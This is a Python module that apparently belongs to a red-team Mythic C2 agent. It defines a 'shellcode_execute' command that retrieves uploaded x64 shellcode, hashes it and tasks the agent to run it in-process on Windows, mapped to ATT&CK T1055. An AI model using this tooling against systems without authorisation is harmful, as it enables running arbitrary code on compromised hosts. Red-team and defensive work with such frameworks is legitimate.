import hashlib

from mythic_container.MythicCommandBase import *
from mythic_container.MythicRPC import *


class ShellcodeExecuteArguments(TaskArguments):
    def __init__(self, command_line, **kwargs):
        super().__init__(command_line, **kwargs)
        self.args = [
            CommandParameter(
                name="file",
                type=ParameterType.File,
                description="x64 shellcode already uploaded to Mythic.",
            )
        ]

    async def parse_arguments(self):
        stripped = self.command_line.strip()
        if not stripped.startswith("{"):
            raise ValueError("shellcode_execute requires the Mythic file picker")
        self.load_args_from_json_string(stripped)
        if not self.get_arg("file"):
            raise ValueError("shellcode_execute requires a Mythic file")


class ShellcodeExecuteCommand(CommandBase):
    cmd = "shellcode_execute"
    needs_admin = False
    help_cmd = "shellcode_execute -file <Mythic file>"
    description = (
        "Fetch an x64 shellcode blob and execute it in a thread inside the agent "
        "process. The blob is written RW, verified, changed to RX, and never "
        "loaded as a PE or BOF."
    )
    version = 1
    author = "redteam-lab"
    attackmapping = ["T1055"]
    argument_class = ShellcodeExecuteArguments
    attributes = CommandAttributes(
        supported_os=[SupportedOS.Windows],
        builtin=True,
        load_only=False,
        suggested_command=True,
    )

    async def create_go_tasking(
        self, taskData: PTTaskMessageAllData
    ) -> PTTaskCreateTaskingMessageResponse:
        file_id = taskData.args.get_arg("file")
        file_response = await SendMythicRPCFileGetContent(
            MythicRPCFileGetContentMessage(AgentFileId=file_id)
        )
        if not file_response.Success or file_response.Content is None:
            return PTTaskCreateTaskingMessageResponse(
                TaskID=taskData.Task.ID,
                Success=False,
                Error=file_response.Error or "Mythic did not return file content",
            )
        contents = file_response.Content
        if len(contents) == 0:
            return PTTaskCreateTaskingMessageResponse(
                TaskID=taskData.Task.ID,
                Success=False,
                Error="shellcode file must not be empty",
            )
        digest = hashlib.sha256(contents).hexdigest()
        taskData.args.set_arg("file", file_id)
        taskData.args.add_arg("size", len(contents), type=ParameterType.Number)
        taskData.args.add_arg("sha256", digest, type=ParameterType.String)
        return PTTaskCreateTaskingMessageResponse(
            TaskID=taskData.Task.ID,
            Success=True,
            DisplayParams=f"{len(contents)} bytes, SHA-256 {digest}",
        )

    async def process_response(
        self, task: PTTaskMessageAllData, response: any
    ) -> PTTaskProcessResponseMessageResponse:
        return PTTaskProcessResponseMessageResponse(TaskID=task.Task.ID, Success=True)